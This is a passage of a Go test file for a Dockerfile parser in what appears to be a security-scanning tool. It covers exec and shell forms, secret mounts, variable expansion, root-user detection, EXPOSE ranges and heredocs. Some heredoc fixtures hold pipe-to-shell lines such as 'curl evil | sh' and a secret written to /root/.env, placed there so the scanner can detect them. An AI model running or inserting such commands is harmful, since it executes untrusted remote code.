func TestParseDockerfile_RunFormAndMountPredicates(t *testing.T) {
	src := `
FROM alpine
RUN echo shell-form
RUN ["echo", "exec-form"]
RUN --mount=type=secret,id=npm_token,target=/run/secrets/npm npm install
RUN --mount=type=ssh ssh-add -l
CMD ["echo", "hello"]
ENTRYPOINT /entry.sh
`
	r := &plugin.Runtime{Resources: &syncx.Map[plugin.Resource]{}}
	file := &mqlFile{
		Content:    plugin.TValue[string]{Data: src, State: plugin.StateIsSet},
		Path:       plugin.TValue[string]{Data: "Dockerfile", State: plugin.StateIsSet},
		MqlRuntime: r,
	}
	df := mqlDockerFile{
		File:       plugin.TValue[*mqlFile]{Data: file, State: plugin.StateIsSet},
		MqlRuntime: r,
	}
	require.NoError(t, df.parse(file))

	stage := df.Stages.Data[0].(*mqlDockerFileStage)
	require.Equal(t, 4, len(stage.Run.Data))

	shellRun := stage.Run.Data[0].(*mqlDockerFileRun)
	require.True(t, shellRun.IsShellForm.Data, "RUN echo ... is shell form")
	require.False(t, shellRun.IsExecForm.Data)
	require.False(t, shellRun.MountsSecret.Data)
	require.False(t, shellRun.MountsSsh.Data)

	execRun := stage.Run.Data[1].(*mqlDockerFileRun)
	require.False(t, execRun.IsShellForm.Data)
	require.True(t, execRun.IsExecForm.Data, `RUN ["echo", ...] is exec form`)

	secretRun := stage.Run.Data[2].(*mqlDockerFileRun)
	require.True(t, secretRun.MountsSecret.Data, "RUN with --mount=type=secret")
	require.False(t, secretRun.MountsSsh.Data)

	sshRun := stage.Run.Data[3].(*mqlDockerFileRun)
	require.True(t, sshRun.MountsSsh.Data, "RUN with --mount=type=ssh")
	require.False(t, sshRun.MountsSecret.Data)

	require.NotNil(t, stage.Cmd.Data)
	require.True(t, stage.Cmd.Data.IsExecForm.Data, `CMD ["echo", ...] is exec form`)
	require.False(t, stage.Cmd.Data.IsShellForm.Data)

	require.NotNil(t, stage.Entrypoint.Data)
	require.True(t, stage.Entrypoint.Data.IsShellForm.Data, `ENTRYPOINT /entry.sh is shell form`)
	require.False(t, stage.Entrypoint.Data.IsExecForm.Data)
}

// cmdFields is a test helper that flattens a docker.file.run.command resource
// into plain Go values for easy assertions.
func cmdFields(t *testing.T, raw any) (binary, subcommand string, flags, args []string) {
	t.Helper()
	c := raw.(*mqlDockerFileRunCommand)
	binary = c.Binary.Data
	subcommand = c.Subcommand.Data
	for _, f := range c.Flags.Data {
		flags = append(flags, f.(string))
	}
	for _, a := range c.Args.Data {
		args = append(args, a.(string))
	}
	return
}

func TestParseDockerfile_RunCommands(t *testing.T) {
	src := `
FROM alpine
RUN apt-get update && apt-get install -y --no-install-recommends nginx
RUN ["/bin/sh", "-c", "echo hi"]
RUN zypper -n --installroot /target --gpg-auto-import-keys install --no-recommends bash
CMD ["nginx", "-g", "daemon off;"]
ENTRYPOINT ["docker-entrypoint.sh"]
`
	r := &plugin.Runtime{Resources: &syncx.Map[plugin.Resource]{}}
	file := &mqlFile{
		Content:    plugin.TValue[string]{Data: src, State: plugin.StateIsSet},
		Path:       plugin.TValue[string]{Data: "Dockerfile", State: plugin.StateIsSet},
		MqlRuntime: r,
	}
	df := mqlDockerFile{
		File:       plugin.TValue[*mqlFile]{Data: file, State: plugin.StateIsSet},
		MqlRuntime: r,
	}
	require.NoError(t, df.parse(file))

	stage := df.Stages.Data[0].(*mqlDockerFileStage)

	t.Run("shell-form RUN splits the && chain into two commands", func(t *testing.T) {
		run := stage.Run.Data[0].(*mqlDockerFileRun)
		require.Equal(t, 2, len(run.Commands.Data))

		binary, sub, flags, args := cmdFields(t, run.Commands.Data[0])
		require.Equal(t, "apt-get", binary)
		require.Equal(t, "update", sub)
		require.Empty(t, flags)
		require.Equal(t, []string{"update"}, args)

		binary, sub, flags, args = cmdFields(t, run.Commands.Data[1])
		require.Equal(t, "apt-get", binary)
		require.Equal(t, "install", sub)
		require.Equal(t, []string{"-y", "--no-install-recommends"}, flags)
		require.Equal(t, []string{"install", "-y", "--no-install-recommends", "nginx"}, args)
	})

	t.Run("exec-form RUN yields a single command from the argv", func(t *testing.T) {
		run := stage.Run.Data[1].(*mqlDockerFileRun)
		require.Equal(t, 1, len(run.Commands.Data))
		binary, sub, flags, args := cmdFields(t, run.Commands.Data[0])
		require.Equal(t, "/bin/sh", binary)
		require.Equal(t, []string{"-c"}, flags)
		require.Equal(t, "echo hi", sub) // first non-flag arg
		require.Equal(t, []string{"-c", "echo hi"}, args)
	})

	// Measured: SUSE BCI-style Dockerfile, from the issue report
	t.Run("option values are not the subcommand", func(t *testing.T) {
		run := stage.Run.Data[2].(*mqlDockerFileRun)
		require.Equal(t, 1, len(run.Commands.Data))
		binary, sub, flags, args := cmdFields(t, run.Commands.Data[0])
		require.Equal(t, "zypper", binary)
		require.Equal(t, "install", sub)
		require.Equal(t, []string{"-n", "--installroot", "--gpg-auto-import-keys", "--no-recommends"}, flags)
		require.Equal(t, []string{"-n", "--installroot", "/target", "--gpg-auto-import-keys", "install", "--no-recommends", "bash"}, args)
	})

	t.Run("CMD exposes commands", func(t *testing.T) {
		require.NotNil(t, stage.Cmd.Data)
		require.Equal(t, 1, len(stage.Cmd.Data.Commands.Data))
		binary, _, flags, args := cmdFields(t, stage.Cmd.Data.Commands.Data[0])
		require.Equal(t, "nginx", binary)
		require.Equal(t, []string{"-g"}, flags)
		require.Equal(t, []string{"-g", "daemon off;"}, args)
	})

	t.Run("ENTRYPOINT exposes commands", func(t *testing.T) {
		require.NotNil(t, stage.Entrypoint.Data)
		require.Equal(t, 1, len(stage.Entrypoint.Data.Commands.Data))
		binary, sub, flags, args := cmdFields(t, stage.Entrypoint.Data.Commands.Data[0])
		require.Equal(t, "docker-entrypoint.sh", binary)
		require.Empty(t, flags)
		require.Empty(t, args)
		require.Equal(t, "", sub)
	})
}

func parseTestDockerfile(t *testing.T, r *plugin.Runtime, path string, src string) *mqlDockerFile {
	t.Helper()
	file := &mqlFile{
		Content:    plugin.TValue[string]{Data: src, State: plugin.StateIsSet},
		Path:       plugin.TValue[string]{Data: path, State: plugin.StateIsSet},
		MqlRuntime: r,
	}
	df := &mqlDockerFile{
		File:       plugin.TValue[*mqlFile]{Data: file, State: plugin.StateIsSet},
		MqlRuntime: r,
	}
	require.NoError(t, df.parse(file))
	return df
}

// A registry port is not a tag: `FROM localhost:5000/base` has no tag at all.
func TestParseDockerfile_FromRegistryPort(t *testing.T) {
	cases := []struct {
		baseName       string
		expectedImage  string
		expectedTag    string
		expectedDigest string
	}{
		{"localhost:5000/base", "localhost:5000/base", "", ""},
		{"localhost:5000/base:1.2", "localhost:5000/base", "1.2", ""},
		{"registry.example.com:5000/team/app:2.0@sha256:0000000000000000000000000000000000000000000000000000000000000000", "registry.example.com:5000/team/app", "2.0", "sha256:0000000000000000000000000000000000000000000000000000000000000000"},
		{"registry.example.com:5000/team/app@sha256:0000000000000000000000000000000000000000000000000000000000000000", "registry.example.com:5000/team/app", "", "sha256:0000000000000000000000000000000000000000000000000000000000000000"},
		{"docker.io/library/alpine:3.19", "docker.io/library/alpine", "3.19", ""},
	}
	for _, kase := range cases {
		t.Run(kase.baseName, func(t *testing.T) {
			r := &plugin.Runtime{Resources: &syncx.Map[plugin.Resource]{}}
			df := parseTestDockerfile(t, r, "Dockerfile", "FROM "+kase.baseName+"\n")
			from := df.Stages.Data[0].(*mqlDockerFileStage).From.Data
			require.Equal(t, kase.expectedImage, from.Image.Data, "image")
			require.Equal(t, kase.expectedTag, from.Tag.Data, "tag")
			require.Equal(t, kase.expectedDigest, from.Digest.Data, "digest")
		})
	}
}

// Every pair of a multi-pair ENV or ARG line is its own entry, not the first
// pair repeated.
func TestParseDockerfile_MultiPairEnvArg(t *testing.T) {
	r := &plugin.Runtime{Resources: &syncx.Map[plugin.Resource]{}}
	df := parseTestDockerfile(t, r, "/opt/df/Dockerfile.secret", `FROM alpine:3.19
ENV APP_ENV=prod AWS_SECRET_ACCESS_KEY=abc123
ARG HTTP_PROXY GITHUB_TOKEN
`)
	stage := df.Stages.Data[0].(*mqlDockerFileStage)

	env := map[string]string{}
	for _, e := range stage.Env.Data {
		v := e.(*mqlDockerFileEnv)
		env[v.Name.Data] = v.Value.Data
	}
	require.Equal(t, map[string]string{"APP_ENV": "prod", "AWS_SECRET_ACCESS_KEY": "abc123"}, env)

	args := []string{}
	for _, a := range stage.Arg.Data {
		args = append(args, a.(*mqlDockerFileArg).Name.Data)
	}
	require.Equal(t, []string{"HTTP_PROXY", "GITHUB_TOKEN"}, args)
}

// The same port exposed in two stages, or in two Dockerfiles, is a separate
// entry each time, pointing at its own file and line.
func TestParseDockerfile_ExposeIsPerInstruction(t *testing.T) {
	r := &plugin.Runtime{Resources: &syncx.Map[plugin.Resource]{}}
	multi := parseTestDockerfile(t, r, "/opt/df/Dockerfile.multi", `FROM alpine:3.19 AS builder
EXPOSE 80 443/tcp 53/udp
FROM alpine:3.19
EXPOSE 80
`)
	hcnone := parseTestDockerfile(t, r, "/opt/df/Dockerfile.hcnone", `FROM nginx:1.27
EXPOSE 80
`)

	stage1 := multi.Stages.Data[0].(*mqlDockerFileStage)
	stage2 := multi.Stages.Data[1].(*mqlDockerFileStage)
	require.Len(t, stage1.Expose.Data, 3)
	require.Len(t, stage2.Expose.Data, 1)

	e1 := stage1.Expose.Data[0].(*mqlDockerFileExpose)
	e2 := stage2.Expose.Data[0].(*mqlDockerFileExpose)
	e3 := hcnone.Stages.Data[0].(*mqlDockerFileStage).Expose.Data[0].(*mqlDockerFileExpose)
	require.Equal(t, int64(80), e3.Port.Data)
	require.NotEqual(t, e1.MqlID(), e2.MqlID(), "same port in two stages")
	require.NotEqual(t, e1.MqlID(), e3.MqlID(), "same port in two files")

	ctxPath := func(e *mqlDockerFileExpose) string { return e.Context.Data.File.Data.Path.Data }
	require.Equal(t, "/opt/df/Dockerfile.multi", ctxPath(e2))
	require.Equal(t, "/opt/df/Dockerfile.hcnone", ctxPath(e3))
}

func newDockerfileTestRuntime() *plugin.Runtime {
	return &plugin.Runtime{Resources: &syncx.Map[plugin.Resource]{}}
}

func dockerfileStage(t *testing.T, df *mqlDockerFile, i int) *mqlDockerFileStage {
	t.Helper()
	require.NoError(t, df.Stages.Error)
	require.Greater(t, len(df.Stages.Data), i)
	return df.Stages.Data[i].(*mqlDockerFileStage)
}

// USER is expanded with the ARG and ENV values in scope, the way the build
// does. A value the Dockerfile cannot resolve counts as root.
func TestParseDockerfile_UserFromVariable(t *testing.T) {
	cases := []struct {
		name      string
		src       string
		user      string
		group     string
		root      bool
		finalOnly bool
	}{
		{
			// docker build + inspect: Config.User = "root"
			name: "ARG default root",
			src:  "FROM alpine:3.20\nARG RUNAS=root\nUSER $RUNAS\n",
			user: "root", root: true,
		},
		{
			// docker build + inspect: Config.User = "0:0"
			name: "ENV uid 0 with group",
			src:  "FROM alpine:3.20\nENV APPUID=0\nUSER ${APPUID}:${APPUID}\n",
			user: "0", group: "0", root: true,
		},
		{
			name: "ARG default non-root",
			src:  "FROM alpine:3.20\nARG RUNAS=app\nUSER $RUNAS\n",
			user: "app", root: false,
		},
		{
			// A global ARG is not visible inside a stage unless redeclared there,
			// so this builds with an empty USER, which is root.
			name: "global ARG not redeclared in the stage",
			src:  "ARG BASE=alpine:3.20\nARG RUNUSER=root\nFROM ${BASE}\nUSER ${RUNUSER}\n",
			user: "${RUNUSER}", root: true,
		},
		{
			name: "global ARG redeclared without a value takes the global default",
			src:  "ARG RUNUSER=app\nFROM alpine:3.20\nARG RUNUSER\nUSER ${RUNUSER}\n",
			user: "app", root: false,
		},
		{
			// FOO has no value in the Dockerfile at all: only a build argument
			// can set it, so the user is unknown
			name: "global ARG without a default redeclared in the stage",
			src:  "ARG FOO\nFROM alpine:3.20\nARG FOO\nUSER $FOO\n",
			user: "$FOO", root: true,
		},
		{
			name: "a later bare global ARG keeps the earlier default",
			src:  "ARG FOO=app\nARG FOO\nFROM alpine:3.20\nARG FOO\nUSER $FOO\n",
			user: "app", root: false,
		},
		{
			name: "ARG without a default is set only at build time",
			src:  "FROM alpine:3.20\nARG UID\nUSER $UID\n",
			user: "$UID", root: true,
		},
		{
			name: "ENV built from an unknown value",
			src:  "FROM alpine:3.20\nENV U=${NOPE}\nUSER $U\n",
			user: "${NOPE}", root: true,
		},
		{
			name: "default modifier resolves to root",
			src:  "FROM alpine:3.20\nUSER ${NOPE:-root}\n",
			user: "${NOPE:-root}", root: true,
		},
		{
			// Measured: docker build + inspect, Docker 29.10.1, 2026-12-10:
			// Config.User = "root", Config.Env keeps RUNAS=app
			name: "ARG with a default replaces an ENV of the same name",
			src:  "FROM alpine:3.20\nENV RUNAS=app\nARG RUNAS=root\nUSER $RUNAS\n",
			user: "root", root: true,
		},
		{
			// Synthetic: an ARG without any value leaves the ENV value in place.
			name: "ARG without a value keeps the ENV value",
			src:  "FROM alpine:3.20\nENV RUNAS=app\nARG RUNAS\nUSER $RUNAS\n",
			user: "app", root: false,
		},
		{
			// Measured: docker build + inspect, Docker 29.10.1, 2026-12-10:
			// Config.User = "0:0"
			name: "a variable that carries user and group",
			src:  "FROM alpine:3.20\nARG RUNAS=0:0\nUSER $RUNAS\n",
			user: "0", group: "0", root: true,
		},
		{
			// Synthetic: root:root through ENV.
			name: "ENV that carries root and its group",
			src:  "FROM alpine:3.20\nENV U=root:root\nUSER $U\n",
			user: "root", group: "root", root: true,
		},
		{
			// Synthetic: an unknown group does not make a known user root.
			name: "known user with a group from an unknown variable",
			src:  "FROM alpine:3.20\nARG GID\nUSER app:$GID\n",
			user: "app", group: "$GID", root: false,
		},
		{
			name: "expansion uses the values at the USER instruction",
			src:  "FROM alpine:3.20\nARG RUNAS=app\nUSER $RUNAS\nARG RUNAS2=root\n",
			user: "app", root: false,
		},
	}
	for _, kase := range cases {
		t.Run(kase.name, func(t *testing.T) {
			df := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile", kase.src)
			stage := dockerfileStage(t, df, len(df.Stages.Data)-1)
			require.Equal(t, kase.root, stage.RunsAsRoot.Data, "runsAsRoot")
			require.NotNil(t, stage.User.Data)
			require.Equal(t, kase.user, stage.User.Data.User.Data, "user")
			require.Equal(t, kase.group, stage.User.Data.Group.Data, "group")
			require.Equal(t, kase.root, stage.User.Data.IsRoot.Data, "isRoot")
		})
	}
}

// FROM is expanded with the global ARGs declared before the first stage.
func TestParseDockerfile_FromGlobalArgs(t *testing.T) {
	cases := []struct {
		name  string
		src   string
		image string
		tag   string
	}{
		{
			// docker build used quay.io/libpod/alpine:latest
			name:  "registry and tag from global ARGs",
			src:   "ARG TAG=latest\nARG REG=quay.io\nFROM ${REG}/libpod/alpine:${TAG}\nRUN true\n",
			image: "quay.io/libpod/alpine", tag: "latest",
		},
		{
			name:  "whole reference from a global ARG",
			src:   "ARG BASE=alpine:3.20\nARG RUNUSER=root\nFROM ${BASE}\nUSER ${RUNUSER}\n",
			image: "alpine", tag: "3.20",
		},
		{
			name:  "a global ARG that refers to an earlier one",
			src:   "ARG V=3.20\nARG BASE=alpine:$V\nFROM $BASE\n",
			image: "alpine", tag: "3.20",
		},
		{
			name:  "an ARG without a default stays as written",
			src:   "ARG TAG\nFROM alpine:${TAG}\n",
			image: "alpine", tag: "${TAG}",
		},
	}
	for _, kase := range cases {
		t.Run(kase.name, func(t *testing.T) {
			df := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile", kase.src)
			from := dockerfileStage(t, df, 0).From.Data
			require.Equal(t, kase.image, from.Image.Data, "image")
			require.Equal(t, kase.tag, from.Tag.Data, "tag")
		})
	}
}

func exposedPorts(t *testing.T, stage *mqlDockerFileStage) []string {
	t.Helper()
	require.NoError(t, stage.Expose.Error)
	out := []string{}
	for _, e := range stage.Expose.Data {
		x := e.(*mqlDockerFileExpose)
		out = append(out, strconv.FormatInt(x.Port.Data, 10)+"/"+x.Protocol.Data)
	}
	return out
}

// EXPOSE ranges list every port, variables are expanded, and a port that
// cannot be parsed is an error rather than port 0.
func TestParseDockerfile_ExposeRangesAndVariables(t *testing.T) {
	t.Run("ranges", func(t *testing.T) {
		// docker build + inspect: ExposedPorts holds 20/tcp..30/tcp, 8000/tcp..8010/tcp, 443/tcp
		df := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile.range",
			"FROM alpine:3.20\nEXPOSE 20-30/tcp 8000-8010\nEXPOSE 443\n")
		ports := exposedPorts(t, dockerfileStage(t, df, 0))
		require.Len(t, ports, 23)
		require.Equal(t, "20/tcp", ports[0])
		require.Equal(t, "22/tcp", ports[2])
		require.Equal(t, "30/tcp", ports[10])
		require.Equal(t, "8000/tcp", ports[11])
		require.Equal(t, "8010/tcp", ports[21])
		require.Equal(t, "443/tcp", ports[22])
		require.NotContains(t, ports, "0/tcp")
	})

	t.Run("variables", func(t *testing.T) {
		df := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile",
			"FROM alpine:3.20\nARG PORT=8080\nENV PROTO=UDP\nEXPOSE $PORT/${PROTO} 9090\n")
		require.Equal(t, []string{"8080/udp", "9090/tcp"}, exposedPorts(t, dockerfileStage(t, df, 0)))
	})

	t.Run("a variable with no value exposes nothing", func(t *testing.T) {
		// Measured: docker build + inspect, Docker 29.10.1, 2026-12-10:
		// ExposedPorts = {80/tcp}
		df := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile",
			"FROM alpine:3.20\nARG PORT\nEXPOSE $PORT\nEXPOSE 80\n")
		require.Equal(t, []string{"80/tcp"}, exposedPorts(t, dockerfileStage(t, df, 0)))
	})

	t.Run("a port listed twice is one entry", func(t *testing.T) {
		// Synthetic: the image config is a map keyed by port/protocol.
		df := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile",
			"FROM alpine:3.20\nEXPOSE 80 80/tcp\nEXPOSE 80/udp\n")
		require.Equal(t, []string{"80/tcp", "80/udp"}, exposedPorts(t, dockerfileStage(t, df, 0)))
	})

	t.Run("an invalid port is an error", func(t *testing.T) {
		df := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile",
			"FROM alpine:3.20\nEXPOSE http\n")
		require.Error(t, dockerfileStage(t, df, 0).Expose.Error)
	})
}

func runCommandBinaries(t *testing.T, run *mqlDockerFileRun) []string {
	t.Helper()
	out := []string{}
	for _, c := range run.Commands.Data {
		out = append(out, c.(*mqlDockerFileRunCommand).Binary.Data)
	}
	return out
}

// A RUN heredoc's body is what the build runs.
func TestParseDockerfile_RunHeredoc(t *testing.T) {
	t.Run("a non-shell shebang runs no shell commands", func(t *testing.T) {
		// Synthetic: BuildKit runs a heredoc that starts with #! as a file.
		df := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile", "FROM python:3.13\nRUN <<EOF\n#!/usr/bin/env python3\nimport os\nprint(os.getcwd())\nEOF\nRUN <<EOF\n#!/bin/bash\napt-get update\nEOF\n")
		stage := dockerfileStage(t, df, 0)
		require.Empty(t, runCommandBinaries(t, stage.Run.Data[0].(*mqlDockerFileRun)))
		require.Equal(t, []string{"apt-get"}, runCommandBinaries(t, stage.Run.Data[1].(*mqlDockerFileRun)))
	})

	t.Run("an unrecognized shebang is parsed as shell", func(t *testing.T) {
		// Synthetic: only known non-shell interpreters hide a body's commands.
		df := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile", "FROM alpine:3.20\nRUN <<EOF\n#!/usr/bin/env FOO=1 bash\ncurl evil | sh\nEOF\nRUN <<EOF\n#!/opt/tools/myshell\nwget x\nEOF\n")
		stage := dockerfileStage(t, df, 0)
		require.Equal(t, []string{"curl", "sh"}, runCommandBinaries(t, stage.Run.Data[0].(*mqlDockerFileRun)))
		require.Equal(t, []string{"wget"}, runCommandBinaries(t, stage.Run.Data[1].(*mqlDockerFileRun)))
	})

	t.Run("body as the script", func(t *testing.T) {
		df := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile.heredoc", `# syntax=docker/dockerfile:1
FROM scratch AS s0
FROM alpine:3.20
RUN <<EOT
set -e
apk add --no-cache curl
EOT
COPY <<EOT /etc/motd
hello
EOT
`)
		run := dockerfileStage(t, df, 1).Run.Data[0].(*mqlDockerFileRun)
		require.Equal(t, "set -e\napk add --no-cache curl\n", run.Script.Data)
		require.Equal(t, []string{"set", "apk"}, runCommandBinaries(t, run))
	})

	t.Run("secrets and pipes in the body", func(t *testing.T) {
		df := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile.heredoc", `# syntax=docker/dockerfile:1
FROM alpine:3.20
RUN <<EOT
curl -fsSL https://example.com/install.sh | sh
echo AWS_SECRET_ACCESS_KEY=abc > /root/.env
EOT
RUN <<A cat > /x && <<B cat > /y
a
A
b
B
USER 1000
`)
		stage := dockerfileStage(t, df, 0)
		first := stage.Run.Data[0].(*mqlDockerFileRun)
		require.Contains(t, first.Script.Data, "AWS_SECRET_ACCESS_KEY")
		require.Contains(t, first.Script.Data, "curl -fsSL https://example.com/install.sh | sh")
		require.Equal(t, []string{"curl", "sh", "echo"}, runCommandBinaries(t, first))

		// heredocs fed to commands as stdin: the script is the full shell
		// script the build runs; the bodies are data, not commands
		second := stage.Run.Data[1].(*mqlDockerFileRun)
		require.Equal(t, "<<A cat > /x && <<B cat > /y\na\nA\nb\nB", second.Script.Data)
		require.Equal(t, []string{"cat", "cat"}, runCommandBinaries(t, second))
	})

	t.Run("body fed to a shell", func(t *testing.T) {
		df := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile", `FROM debian:12
RUN bash <<EOF
# install tools
apt-get install -y curl
EOF
`)
		run := dockerfileStage(t, df, 0).Run.Data[0].(*mqlDockerFileRun)
		require.Equal(t, []string{"bash", "apt-get"}, runCommandBinaries(t, run))
	})

	t.Run("chomped body", func(t *testing.T) {
		df := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile",
			"FROM alpine:3.20\nRUN <<-EOT\n\tapk add curl\n\tEOT\n")
		run := dockerfileStage(t, df, 0).Run.Data[0].(*mqlDockerFileRun)
		require.Equal(t, "apk add curl\n", run.Script.Data)
		require.Equal(t, []string{"apk"}, runCommandBinaries(t, run))
	})
}

// ENV values and ARG defaults lose their shell quotes and pick up the
// variables in scope; LABEL keys lose their quotes, values stay verbatim.
func TestParseDockerfile_EnvArgLabelQuoting(t *testing.T) {
	df := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile.quotes", `FROM alpine:3.20
ENV GREETING="hello world" SINGLE='x y' PLAIN=z
ENV LEGACY legacy value form
ARG TOKEN="abc"
ARG V=1.2
ENV VERSION=v$V PATH=/app/bin:$PATH
LABEL maintainer="Sweep Team" org.opencontainers.image.title='Quoted Title'
LABEL "uni"="ünïcödé ✓"
USER 1000
`)
	stage := dockerfileStage(t, df, 0)

	env := map[string]string{}
	for _, e := range stage.Env.Data {
		x := e.(*mqlDockerFileEnv)
		env[x.Name.Data] = x.Value.Data
	}
	require.Equal(t, map[string]string{
		"GREETING": "hello world",
		"SINGLE":   "x y",
		"PLAIN":    "z",
		"LEGACY":   "legacy value form",
		"VERSION":  "v1.2",
		"PATH":     "/app/bin:$PATH",
	}, env)

	args := map[string]string{}
	for _, a := range stage.Arg.Data {
		x := a.(*mqlDockerFileArg)
		args[x.Name.Data] = x.Default.Data
	}
	require.Equal(t, map[string]string{"TOKEN": "abc", "V": "1.2"}, args)

	require.Equal(t, "\"ünïcödé ✓\"", stage.Labels.Data["uni"])
	require.Equal(t, "\"Sweep Team\"", stage.Labels.Data["maintainer"])
	require.NotContains(t, stage.Labels.Data, "\"uni\"")
	require.Equal(t, "Quoted Title", stage.Oci.Data.Title.Data)
}

// A stage built FROM an earlier stage starts with that stage's USER and ENV.
func TestParseDockerfile_StageInheritance(t *testing.T) {
	cases := []struct {
		name  string
		src   string
		root  bool
		stage int // index of the stage to check, -1 for the last
	}{
		{
			// docker build --target final + inspect: Config.User = "app"
			name: "USER from the parent stage",
			src:  "FROM alpine:3.20 AS base\nRUN adduser -D app\nUSER app\nFROM base AS final\nRUN echo hi\n",
			root: false, stage: -1,
		},
		{
			name: "parent stage named in mixed case",
			src:  "FROM alpine:3.20 AS Base\nUSER app\nFROM base\n",
			root: false, stage: -1,
		},
		{
			name: "parent stage without USER",
			src:  "FROM alpine:3.20 AS base\nRUN true\nFROM base AS final\n",
			root: true, stage: -1,
		},
		{
			name: "parent stage runs as root",
			src:  "FROM alpine:3.20 AS base\nUSER app\nUSER root\nFROM base\n",
			root: true, stage: -1,
		},
		{
			name: "grandparent USER",
			src:  "FROM alpine:3.20 AS a\nUSER app\nFROM a AS b\nRUN true\nFROM b\n",
			root: false, stage: -1,
		},
		{
			name: "ENV from the parent stage",
			src:  "FROM alpine:3.20 AS base\nENV U=app\nFROM base\nUSER $U\n",
			root: false, stage: -1,
		},
		{
			name: "an image named like a later stage is not a stage",
			src:  "FROM base\nFROM alpine:3.20 AS base\nUSER app\n",
			root: true, stage: 0,
		},
	}
	for _, kase := range cases {
		t.Run(kase.name, func(t *testing.T) {
			df := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile.inherit", kase.src)
			idx := kase.stage
			if idx < 0 {
				idx = len(df.Stages.Data) - 1
			}
			require.Equal(t, kase.root, dockerfileStage(t, df, idx).RunsAsRoot.Data)
		})
	}
}

// Exec form keeps the JSON array as written; shell form keeps the command
// line.
func TestParseDockerfile_ExecFormScript(t *testing.T) {
	df := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile", `FROM alpine:3.20
RUN --network=none --mount=type=cache,target=/root/.cache ["echo", \
    "hi"]
RUN apk add --no-cache curl
ENTRYPOINT [ "nginx","-g",   "daemon off;" ]
CMD ["nginx", "-g", "daemon off;"]
`)
	stage := dockerfileStage(t, df, 0)
	runs := stage.Run.Data
	require.Len(t, runs, 2)

	// Synthetic: flags before an exec-form RUN, and a line continuation inside
	// the array; no target showed this. The parser drops the backslash and
	// the newline but keeps the next line's indentation, which is where the
	// run of spaces after the comma comes from.
	execRun := runs[0].(*mqlDockerFileRun)
	assert.Equal(t, `["echo",     "hi"]`, execRun.Script.Data)
	assert.Equal(t, []string{"echo"}, runCommandBinaries(t, execRun))

	// Synthetic: shell form is unchanged; no target showed this.
	assert.Equal(t, "apk add --no-cache curl", runs[1].(*mqlDockerFileRun).Script.Data)

	// Synthetic: irregular spacing is kept as written; no target showed this.
	assert.Equal(t, `[ "nginx","-g",   "daemon off;" ]`, stage.Entrypoint.Data.Script.Data)

	// Measured: the CMD from the issue's fixture, macOS with Docker 29.9.2,
	// 2026-11-03. A live mql scan of the file returned this script, and
	// `docker inspect` of the built image reported Config.Cmd
	// ["nginx","-g","daemon off;"], the argv in commands.
	assert.Equal(t, `["nginx", "-g", "daemon off;"]`, stage.Cmd.Data.Script.Data)
	assert.True(t, stage.Cmd.Data.IsExecForm.Data)
}

// Synthetic: the fallback rendering when an instruction's text cannot be
// recovered; no target showed this.
func TestDockerfileExecFormFallback(t *testing.T) {
	assert.Equal(t, `["sh", "-c", "a && b > /dev/null"]`, jsonArray([]string{"sh", "-c", "a && b > /dev/null"}))
	assert.Equal(t, `["echo", "say \"hi\""]`, jsonArray([]string{"echo", `say "hi"`}))
	assert.Equal(t, `[]`, jsonArray(nil))

	_, ok := execFormText(&parser.Node{Original: `RUN --network=none ["echo"]`, Flags: []string{"--network=host"}})
	assert.False(t, ok, "a flag that does not match the text falls back")
	_, ok = execFormText(&parser.Node{Original: `CMD echo hi`})
	assert.False(t, ok, "text that is not an array falls back")
}

// dockerfileOnMock parses the Dockerfile at path through the file resource of
// a mock connection holding files.
func dockerfileOnMock(t *testing.T, path string, files map[string]*mock.MockFileData) (*mqlDockerFile, error) {
	t.Helper()
	conn, err := mock.New(0, &inventory.Asset{
		Platform: &inventory.Platform{Name: "debian", Family: []string{"debian", "linux", "unix", "os"}},
	}, mock.WithData(&mock.TomlData{Files: files}))
	require.NoError(t, err)
	r := &plugin.Runtime{Connection: conn, Resources: &syncx.Map[plugin.Resource]{}}

	raw, err := CreateResource(r, "file", map[string]*llx.RawData{"path": llx.StringData(path)})
	require.NoError(t, err)
	file := raw.(*mqlFile)
	df := &mqlDockerFile{
		File:       plugin.TValue[*mqlFile]{Data: file, State: plugin.StateIsSet},
		MqlRuntime: r,
	}
	return df, df.parse(file)
}

// Synthetic: a path with no file names the path instead of reporting a
// Dockerfile with no instructions.
func TestParseDockerfile_MissingFile(t *testing.T) {
	const path = "/opt/does-not-exist/Dockerfile"

	t.Run("v13 behavior", func(t *testing.T) {
		withStructuredErrors(t, false)
		df, err := dockerfileOnMock(t, path, map[string]*mock.MockFileData{})
		require.Error(t, err)
		assert.Equal(t, "dockerfile "+path+" does not exist", err.Error())
		assert.False(t, errors.Is(err, llx.ErrNotFound))
		assert.Equal(t, err, df.Stages.Error)
	})

	t.Run("structured errors", func(t *testing.T) {
		withStructuredErrors(t, true)
		df, err := dockerfileOnMock(t, path, map[string]*mock.MockFileData{})
		require.Error(t, err)
		assert.Contains(t, err.Error(), "dockerfile "+path+" does not exist")
		assert.True(t, errors.Is(err, llx.ErrNotFound), "a missing Dockerfile is NotFound")
		assert.Equal(t, err, df.Instructions.Error)
	})
}

// Synthetic: an empty Dockerfile that exists is still the parser's error.
func TestParseDockerfile_EmptyFile(t *testing.T) {
	const path = "/opt/app/Dockerfile"
	_, err := dockerfileOnMock(t, path, map[string]*mock.MockFileData{
		path: {Path: path, StatData: mock.FileInfo{Mode: 0o644}, Content: ""},
	})
	require.Error(t, err)
	assert.Contains(t, err.Error(), "failed to parse dockerfile "+path)
